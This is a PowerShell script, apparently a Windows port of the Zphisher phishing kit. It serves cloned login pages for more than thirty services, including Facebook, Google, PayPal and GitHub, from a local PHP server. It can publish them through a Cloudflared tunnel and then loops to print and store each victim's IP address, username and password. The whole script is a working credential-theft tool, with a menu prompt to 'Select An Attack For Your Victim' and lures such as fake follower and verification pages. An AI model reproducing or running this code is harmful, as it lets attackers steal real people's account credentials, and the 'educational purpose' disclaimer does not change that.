#Requires -Version 5.1

$Version = "2.3.5"
$ServerHost = "127.0.0.1"
$Port = 8080
$BaseDir = $PSScriptRoot

function Setup-Directories {
    if (!(Test-Path "$BaseDir\.server")) { New-Item -ItemType Directory -Path "$BaseDir\.server" -Force | Out-Null }
    if (!(Test-Path "$BaseDir\auth")) { New-Item -ItemType Directory -Path "$BaseDir\auth" -Force | Out-Null }
    if (Test-Path "$BaseDir\.server\www") { Remove-Item -Recurse -Force "$BaseDir\.server\www" }
    New-Item -ItemType Directory -Path "$BaseDir\.server\www" -Force | Out-Null
    if (Test-Path "$BaseDir\.server\.loclx") { Remove-Item -Force "$BaseDir\.server\.loclx" }
    if (Test-Path "$BaseDir\.server\.cld.log") { Remove-Item -Force "$BaseDir\.server\.cld.log" }
}

function Stop-ExistingProcesses {
    @('php', 'cloudflared', 'loclx') | ForEach-Object {
        Get-Process -Name $_ -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
    }
}

function Show-Banner {
    Clear-Host
    Write-Host ' ______      _     _     _               '
    Write-Host '|___  /     | |   (_)   | |              '
    Write-Host '   / / _ __ | |__  _ ___| |__   ___ _ __ '
    Write-Host '  / / | ''_ \| ''_ \| / __| ''_ \ / _ \ ''__|'
    Write-Host ' / /__| |_) | | | | \__ \ | | |  __/ |   '
    Write-Host '/_____| .__/|_| |_|_|___/_| |_|\___|_|   '
    Write-Host '      | |                                '
    Write-Host '      |_|                Version : ' $Version
    Write-Host ''
    Write-Host ' Tool Created by htr-tech (tahmid.rayat)'
}

function Show-BannerSmall {
    Clear-Host
    Write-Host '  ░▀▀█░█▀█░█░█░▀█▀░█▀▀░█░█░█▀▀░█▀▄'
    Write-Host '  ░▄▀░░█▀▀░█▀█░░█░░▀▀█░█▀█░█▀▀░█▀▄'
    Write-Host '  ░▀▀▀░▀░░░▀░▀░▀▀▀░▀▀▀░▀░▀░▀▀▀░▀░▀  ' $Version
}

function Test-Dependencies {
    Write-Host "`n"
    Write-Host ' Checking required packages...'
    $missing = @()
    if (!(Get-Command php -ErrorAction SilentlyContinue)) { $missing += 'PHP' }
    if (!(Get-Command curl -ErrorAction SilentlyContinue)) { $missing += 'curl' }
    if ($missing.Count -gt 0) {
        Write-Host ' Missing: ' ($missing -join ', ')
        Write-Host 'Install PHP from https://windows.php.net/download/'
        Write-Host 'Add PHP to your PATH, then restart PowerShell.'
        exit 1
    } else {
        Write-Host 'All packages found.'
    }
}

function Download-Binary {
    param([string]$Url, [string]$OutputName)
    $file = [System.IO.Path]::GetFileName($Url)
    if (Test-Path "$BaseDir\$file") { Remove-Item -Force "$BaseDir\$file" }
    if (Test-Path "$BaseDir\.server\$OutputName") { Remove-Item -Force "$BaseDir\.server\$OutputName" }
    try {
        Invoke-WebRequest -Uri $Url -OutFile "$BaseDir\$file" -UseBasicParsing -ErrorAction Stop
    } catch {
        Write-Host "`n"
        Write-Host ' Failed to download ' $OutputName '.'
        exit 1
    }
    if (Test-Path "$BaseDir\$file") {
        if ($file -like '*.zip') {
            $tempDir = "$BaseDir\.temp_extract"
            Expand-Archive -Path "$BaseDir\$file" -DestinationPath $tempDir -Force
            $extracted = Get-ChildItem -Path $tempDir -Recurse -File | Where-Object { $_.Name -eq $OutputName } | Select-Object -First 1
            if ($extracted) { Move-Item -Force $extracted.FullName "$BaseDir\.server\$OutputName" }
            Remove-Item -Recurse -Force $tempDir
        } else {
            Move-Item -Force "$BaseDir\$file" "$BaseDir\.server\$OutputName"
        }
    }
}

function Install-Cloudflared {
    if (Test-Path "$BaseDir\.server\cloudflared.exe") {
        Write-Host "`n"
        Write-Host ' Cloudflared already installed.'
        return
    }
    Write-Host "`n"
    Write-Host ' Installing Cloudflared...'
    $arch = $env:PROCESSOR_ARCHITECTURE
    if ($arch -eq 'AMD64') {
        Download-Binary 'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-amd64.exe' 'cloudflared.exe'
    } elseif ($arch -eq 'ARM64') {
        Download-Binary 'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-arm64.exe' 'cloudflared.exe'
    } else {
        Download-Binary 'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-386.exe' 'cloudflared.exe'
    }
    if (Test-Path "$BaseDir\.server\cloudflared.exe") {
        Write-Host 'Cloudflared installed successfully.'
    }
}

function Setup-Site {
    param([string]$SiteName)
    Write-Host "`n"
    Write-Host ' Setting up server...'
    Copy-Item -Recurse -Force "$BaseDir\.sites\$SiteName\*" "$BaseDir\.server\www\"
    Copy-Item -Force "$BaseDir\.sites\ip.php" "$BaseDir\.server\www\"
    $serverUrl = 'http://' + $ServerHost + ':' + $Port
    Write-Host ' Starting PHP server on ' $serverUrl ' ...'
    Start-Process -FilePath 'php' -ArgumentList '-S', "$ServerHost`:$Port", '-t', "$BaseDir\.server\www" -WindowStyle Hidden -WorkingDirectory "$BaseDir\.server\www"
    Start-Sleep -Seconds 2
}

function Capture-Data {
    Write-Host ' Waiting for Login Info, Ctrl+C to exit...'
    while ($true) {
        if (Test-Path "$BaseDir\.server\www\ip.txt") {
            $ipContent = Get-Content "$BaseDir\.server\www\ip.txt" -Raw
            $IP = ($ipContent -split 'IP: ')[1].Trim()
            Write-Host "`n`n"
            Write-Host ' Victim IP : ' $IP
            Write-Host ' Saved in : auth\ip.txt'
            Add-Content -Path "$BaseDir\auth\ip.txt" -Value $ipContent
            Remove-Item -Force "$BaseDir\.server\www\ip.txt"
        }
        Start-Sleep -Milliseconds 750
        if (Test-Path "$BaseDir\.server\www\usernames.txt") {
            $lines = Get-Content "$BaseDir\.server\www\usernames.txt"
            $ACCOUNT = ($lines | Where-Object { $_ -match 'Username:' }) -replace '.*Username:\s*', ''
            $PASSWORD = ($lines | Where-Object { $_ -match 'Pass:' }) -replace '.*Pass:\s*', ''
            Write-Host "`n`n"
            Write-Host ' Account : ' $ACCOUNT
            Write-Host "`n"
            Write-Host ' Password : ' $PASSWORD
            Write-Host "`n"
            Write-Host ' Saved in : auth\usernames.dat'
            $rawContent = Get-Content "$BaseDir\.server\www\usernames.txt" -Raw
            Add-Content -Path "$BaseDir\auth\usernames.dat" -Value $rawContent
            Remove-Item -Force "$BaseDir\.server\www\usernames.txt"
        }
        Start-Sleep -Milliseconds 750
    }
}

function Start-CloudflaredTunnel {
    param([string]$SiteName)
    Stop-ExistingProcesses
    Setup-Site $SiteName
    Write-Host "`n"
    $serverUrl = 'http://' + $ServerHost + ':' + $Port
    Write-Host ' Initializing... ( ' $serverUrl ' )'
    Write-Host "`n"
    Write-Host ' Launching Cloudflared...'
    Start-Process -FilePath "$BaseDir\.server\cloudflared.exe" -ArgumentList 'tunnel', '--url', $serverUrl, '--logfile', "$BaseDir\.server\.cld.log" -WindowStyle Hidden
    Start-Sleep -Seconds 10
    $cldContent = Get-Content "$BaseDir\.server\.cld.log" -Raw -ErrorAction SilentlyContinue
    $cldUrl = [regex]::Match($cldContent, 'https://[-0-9a-z]*\.trycloudflare\.com').Value
    if ($cldUrl) {
        Write-Host "`n"
        Write-Host ' URL 1 : ' $cldUrl
    } else {
        Write-Host "`n"
        Write-Host ' Could not detect Cloudflared URL. Check .server\.cld.log'
    }
    Capture-Data
}

function Start-Localhost {
    param([string]$SiteName)
    Stop-ExistingProcesses
    Setup-Site $SiteName
    Clear-Host
    Show-BannerSmall
    Write-Host "`n"
    $serverUrl = 'http://' + $ServerHost + ':' + $Port
    Write-Host ' Successfully Hosted at : ' $serverUrl
    Capture-Data
}

function Show-TunnelMenu {
    param([string]$SiteName)
    Clear-Host
    Show-BannerSmall
    Write-Host ''
    Write-Host ' 01. Localhost'
    Write-Host ' 02. Cloudflared  (Auto Detects)'
    Write-Host ''
    $choice = Read-Host ' Select a port forwarding service'
    switch ($choice) {
        { $_ -in '1', '01' } { Start-Localhost $SiteName }
        { $_ -in '2', '02' } { Start-CloudflaredTunnel $SiteName }
        default {
            Write-Host "`n"
            Write-Host ' Invalid Option, Try Again...'
            Start-Sleep -Seconds 1
            Show-TunnelMenu $SiteName
        }
    }
}

function Site-Facebook {
    Clear-Host; Show-BannerSmall; Write-Host ''
    Write-Host ' 01. Traditional Login Page'
    Write-Host ' 02. Advanced Voting Poll Login Page'
    Write-Host ' 03. Fake Security Login Page'
    Write-Host ' 04. Facebook Messenger Login Page'
    Write-Host ''
    $choice = Read-Host ' Select an option'
    switch ($choice) {
        { $_ -in '1', '01' } { Show-TunnelMenu 'facebook' }
        { $_ -in '2', '02' } { Show-TunnelMenu 'fb_advanced' }
        { $_ -in '3', '03' } { Show-TunnelMenu 'fb_security' }
        { $_ -in '4', '04' } { Show-TunnelMenu 'fb_messenger' }
        default { Write-Host "`nInvalid..."; Start-Sleep 1; Site-Facebook }
    }
}

function Site-Instagram {
    Clear-Host; Show-BannerSmall; Write-Host ''
    Write-Host ' 01. Traditional Login Page'
    Write-Host ' 02. Auto Followers Login Page'
    Write-Host ' 03. 1000 Followers Login Page'
    Write-Host ' 04. Blue Badge Verify Login Page'
    Write-Host ''
    $choice = Read-Host ' Select an option'
    switch ($choice) {
        { $_ -in '1', '01' } { Show-TunnelMenu 'instagram' }
        { $_ -in '2', '02' } { Show-TunnelMenu 'ig_followers' }
        { $_ -in '3', '03' } { Show-TunnelMenu 'insta_followers' }
        { $_ -in '4', '04' } { Show-TunnelMenu 'ig_verify' }
        default { Write-Host "`nInvalid..."; Start-Sleep 1; Site-Instagram }
    }
}

function Site-Gmail {
    Clear-Host; Show-BannerSmall; Write-Host ''
    Write-Host ' 01. Gmail Old Login Page'
    Write-Host ' 02. Gmail New Login Page'
    Write-Host ' 03. Advanced Voting Poll'
    Write-Host ''
    $choice = Read-Host ' Select an option'
    switch ($choice) {
        { $_ -in '1', '01' } { Show-TunnelMenu 'google' }
        { $_ -in '2', '02' } { Show-TunnelMenu 'google_new' }
        { $_ -in '3', '03' } { Show-TunnelMenu 'google_poll' }
        default { Write-Host "`nInvalid..."; Start-Sleep 1; Site-Gmail }
    }
}

function Show-MainMenu {
    Clear-Host
    Show-Banner
    Write-Host ''
    Write-Host ' Select An Attack For Your Victim '
    Write-Host ''
    Write-Host ' 01. Facebook        11. Twitch         21. DeviantArt'
    Write-Host ' 02. Instagram       12. Pinterest      22. Badoo'
    Write-Host ' 03. Google          13. Snapchat       23. Origin'
    Write-Host ' 04. Microsoft       14. Linkedin       24. DropBox'
    Write-Host ' 05. Netflix         15. Ebay           25. Yahoo'
    Write-Host ' 06. Paypal          16. Quora          26. Wordpress'
    Write-Host ' 07. Steam           17. Protonmail     27. Yandex'
    Write-Host ' 08. Twitter         18. Spotify        28. StackoverFlow'
    Write-Host ' 09. Playstation     19. Reddit         29. Vk'
    Write-Host ' 10. Tiktok          20. Adobe          30. XBOX'
    Write-Host ' 31. Mediafire       32. Gitlab         33. Github'
    Write-Host ' 34. Discord         35. Roblox'
    Write-Host ''
    Write-Host ' 99. About           00. Exit'
    Write-Host ''
    $choice = Read-Host ' Select an option'
    switch ($choice) {
        { $_ -in '1', '01' } { Site-Facebook }
        { $_ -in '2', '02' } { Site-Instagram }
        { $_ -in '3', '03' } { Site-Gmail }
        '4'  { Show-TunnelMenu 'microsoft' }
        '5'  { Show-TunnelMenu 'netflix' }
        '6'  { Show-TunnelMenu 'paypal' }
        '7'  { Show-TunnelMenu 'steam' }
        '8'  { Show-TunnelMenu 'twitter' }
        '9'  { Show-TunnelMenu 'playstation' }
        '10' { Show-TunnelMenu 'tiktok' }
        '11' { Show-TunnelMenu 'twitch' }
        '12' { Show-TunnelMenu 'pinterest' }
        '13' { Show-TunnelMenu 'snapchat' }
        '14' { Show-TunnelMenu 'linkedin' }
        '15' { Show-TunnelMenu 'ebay' }
        '16' { Show-TunnelMenu 'quora' }
        '17' { Show-TunnelMenu 'protonmail' }
        '18' { Show-TunnelMenu 'spotify' }
        '19' { Show-TunnelMenu 'reddit' }
        '20' { Show-TunnelMenu 'adobe' }
        '21' { Show-TunnelMenu 'deviantart' }
        '22' { Show-TunnelMenu 'badoo' }
        '23' { Show-TunnelMenu 'origin' }
        '24' { Show-TunnelMenu 'dropbox' }
        '25' { Show-TunnelMenu 'yahoo' }
        '26' { Show-TunnelMenu 'wordpress' }
        '27' { Show-TunnelMenu 'yandex' }
        '28' { Show-TunnelMenu 'stackoverflow' }
        '29' { Show-TunnelMenu 'vk' }
        '30' { Show-TunnelMenu 'xbox' }
        '31' { Show-TunnelMenu 'mediafire' }
        '32' { Show-TunnelMenu 'gitlab' }
        '33' { Show-TunnelMenu 'github' }
        '34' { Show-TunnelMenu 'discord' }
        '35' { Show-TunnelMenu 'roblox' }
        '99' { Show-About }
        { $_ -in '0', '00' } { exit }
        default {
            Write-Host "`n"
            Write-Host ' Invalid Option, Try Again...'
            Start-Sleep -Seconds 1
            Show-MainMenu
        }
    }
}

function Show-About {
    Clear-Host
    Show-Banner
    Write-Host ''
    Write-Host ' Author   : TAHMID RAYAT [ HTR-TECH ]'
    Write-Host ' Github   : https://github.com/htr-tech'
    Write-Host ' Version  : ' $Version
    Write-Host ''
    Write-Host ' Warning:'
    Write-Host '  This Tool is made for educational purpose'
    Write-Host '  only ! Author will not be responsible for'
    Write-Host '  any misuse of this toolkit !'
    Write-Host ''
    Write-Host ' 00. Main Menu     99. Exit'
    Write-Host ''
    $choice = Read-Host ' Select an option'
    switch ($choice) {
        '99' { exit }
        { $_ -in '0', '00' } { Show-MainMenu }
        default { Write-Host "`nInvalid..."; Start-Sleep 1; Show-About }
    }
}

# Main
try {
    Setup-Directories
    Stop-ExistingProcesses
    Test-Dependencies
    Install-Cloudflared
    Show-MainMenu
} finally {
    Stop-ExistingProcesses
    Write-Host "`n"
    Write-Host 'Cleanup complete. Have a good day.'
}
